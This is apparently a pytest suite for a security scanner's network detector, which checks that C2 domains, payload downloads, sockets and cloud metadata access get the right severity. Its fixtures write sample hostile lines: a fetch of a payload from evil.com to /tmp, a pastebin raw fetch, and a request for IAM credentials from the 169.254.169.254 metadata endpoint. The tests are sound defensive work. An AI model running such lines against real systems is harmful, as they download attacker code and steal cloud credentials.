import pytest
import tempfile
import asyncio
from pathlib import Path
import sys

sys.path.insert(0, str(Path(__file__).parent.parent.parent))

from app.services.network_detection import NetworkDetector
from app.schemas import FindingCategory, FindingSeverity


class TestNetworkDetector:
    @pytest.fixture
    def detector(self):
        return NetworkDetector()

    @pytest.fixture
    def fixtures_dir(self):
        return Path(__file__).parent / "fixtures" / "security"

    @pytest.mark.asyncio
    async def test_python_normal_requests(self, detector, fixtures_dir):
        repo_path = fixtures_dir
        result = await detector.analyze(str(repo_path))
        # Normal requests should produce INFO/LOW findings
        url_findings = [f for f in result.findings if f.rule_id == "NET-URL"]
        assert len(url_findings) >= 1

    @pytest.mark.asyncio
    async def test_hardcoded_ip_detection(self, detector, fixtures_dir):
        repo_path = fixtures_dir
        result = await detector.analyze(str(repo_path))
        ip_findings = [f for f in result.findings if f.rule_id == "NET-IP"]
        # Should detect 192.168.1.100 and 203.0.113.50
        assert len(ip_findings) >= 2

    @pytest.mark.asyncio
    async def test_cloud_metadata_detection(self, detector, fixtures_dir):
        repo_path = fixtures_dir
        result = await detector.analyze(str(repo_path))
        metadata_findings = [f for f in result.findings if f.rule_id == "NET-CLOUD-METADATA"]
        assert len(metadata_findings) >= 1
        assert metadata_findings[0].severity in [FindingSeverity.HIGH, FindingSeverity.CRITICAL]

    @pytest.mark.asyncio
    async def test_c2_detection(self, detector, fixtures_dir):
        repo_path = fixtures_dir
        result = await detector.analyze(str(repo_path))
        c2_findings = [f for f in result.findings if f.rule_id == "NET-C2"]
        assert len(c2_findings) >= 1
        assert c2_findings[0].severity == FindingSeverity.CRITICAL

    @pytest.mark.asyncio
    async def test_download_behavior_detection(self, detector, fixtures_dir):
        repo_path = fixtures_dir
        result = await detector.analyze(str(repo_path))
        download_findings = [f for f in result.findings if f.rule_id.startswith("NET-DOWNLOAD")]
        assert len(download_findings) >= 1
        assert download_findings[0].severity == FindingSeverity.HIGH

    @pytest.mark.asyncio
    async def test_socket_detection(self, detector, fixtures_dir):
        repo_path = fixtures_dir
        result = await detector.analyze(str(repo_path))
        socket_findings = [f for f in result.findings if f.rule_id.startswith("NET-SOCKET")]
        # Should detect socket connections in malicious files
        assert len(socket_findings) >= 1

    @pytest.mark.asyncio
    async def test_suspicious_tld_detection(self, detector, fixtures_dir):
        repo_path = fixtures_dir
        result = await detector.analyze(str(repo_path))
        domain_findings = [f for f in result.findings if f.rule_id == "NET-DOMAIN"]
        suspicious_tld_findings = [f for f in domain_findings if f.metadata.get("suspicious_tld")]
        assert len(suspicious_tld_findings) >= 1

    @pytest.mark.asyncio
    async def test_c2_domain_detection(self, detector, fixtures_dir):
        repo_path = fixtures_dir
        result = await detector.analyze(str(repo_path))
        domain_findings = [f for f in result.findings if f.rule_id == "NET-DOMAIN"]
        c2_findings = [f for f in domain_findings if f.metadata.get("suspicious_domain")]
        assert len(c2_findings) >= 1

    @pytest.mark.asyncio
    async def test_private_ip_low_severity(self, detector, fixtures_dir):
        repo_path = fixtures_dir
        result = await detector.analyze(str(repo_path))
        ip_findings = [f for f in result.findings if f.rule_id == "NET-IP"]
        private_findings = [f for f in ip_findings if f.metadata.get("private")]
        # Should detect 192.168.x.x, 10.x.x.x, 127.0.0.1 as private/low
        assert len(private_findings) >= 1
        for f in private_findings:
            assert f.severity == FindingSeverity.LOW

    @pytest.mark.asyncio
    async def test_placeholder_exclusion(self, detector, fixtures_dir):
        repo_path = fixtures_dir
        result = await detector.analyze(str(repo_path))
        # Placeholders like example.com should be INFO severity
        example_findings = [f for f in result.findings if "example.com" in f.metadata.get("domain", "") or "example.com" in f.metadata.get("url", "")]
        # These should be INFO severity, not higher
        for f in example_findings:
            assert f.severity in [FindingSeverity.INFO, FindingSeverity.LOW]

    @pytest.mark.asyncio
    async def test_clean_files_no_high_findings(self, detector):
        with tempfile.TemporaryDirectory() as tmpdir:
            repo_path = Path(tmpdir)
            (repo_path / "clean.py").write_text("""
import requests
response = requests.get("https://api.github.com/users/octocat")
print(response.json())
""")
            result = await detector.analyze(str(repo_path))
            high_findings = [f for f in result.findings if f.severity in (FindingSeverity.HIGH, FindingSeverity.CRITICAL)]
            assert len(high_findings) == 0

    def test_supported_languages(self, detector):
        languages = detector.get_supported_languages()
        assert "all" in languages

    def test_finding_structure(self, detector):
        with tempfile.TemporaryDirectory() as tmpdir:
            repo_path = Path(tmpdir)
            (repo_path / "test.py").write_text('requests.get("http://evil.com/payload")')
            result = asyncio.run(detector.analyze(str(repo_path)))
            
            for finding in result.findings:
                assert finding.file_path is not None
                assert finding.line_start is not None
                assert finding.rule_id is not None
                assert finding.severity in FindingSeverity
                assert finding.category == FindingCategory.NETWORK
                assert finding.tool == "network_detector"
                assert finding.confidence is not None
                assert 0 <= finding.confidence <= 1
                assert finding.code_snippet is not None
                assert finding.description is not None
                assert finding.title is not None
                assert "secret_type" in finding.metadata or "url" in finding.metadata or "ip" in finding.metadata or "domain" in finding.metadata

    @pytest.mark.asyncio
    async def test_download_behavior_severity(self, detector):
        with tempfile.TemporaryDirectory() as tmpdir:
            repo_path = Path(tmpdir)
            (repo_path / "test.py").write_text('requests.get("http://evil.com/payload")\nwith open("/tmp/payload", "w") as f: f.write(response.text)')
            result = await detector.analyze(str(repo_path))
            download_findings = [f for f in result.findings if f.rule_id.startswith("NET-DOWNLOAD")]
            for f in download_findings:
                assert f.severity == FindingSeverity.HIGH

    @pytest.mark.asyncio
    async def test_c2_critical_severity(self, detector):
        with tempfile.TemporaryDirectory() as tmpdir:
            repo_path = Path(tmpdir)
            (repo_path / "test.py").write_text('requests.get("https://pastebin.com/raw/payload")')
            result = await detector.analyze(str(repo_path))
            c2_findings = [f for f in result.findings if f.rule_id == "NET-C2"]
            for f in c2_findings:
                assert f.severity == FindingSeverity.CRITICAL

    @pytest.mark.asyncio
    async def test_cloud_metadata_critical_when_credentials(self, detector):
        with tempfile.TemporaryDirectory() as tmpdir:
            repo_path = Path(tmpdir)
            (repo_path / "test.py").write_text('requests.get("http://169.254.169.254/latest/meta-data/iam/security-credentials/", headers={"Authorization": "Bearer token"})')
            result = await detector.analyze(str(repo_path))
            metadata_findings = [f for f in result.findings if f.rule_id == "NET-CLOUD-METADATA"]
            for f in metadata_findings:
                assert f.severity == FindingSeverity.CRITICAL
                assert f.metadata.get("has_credential_context") == True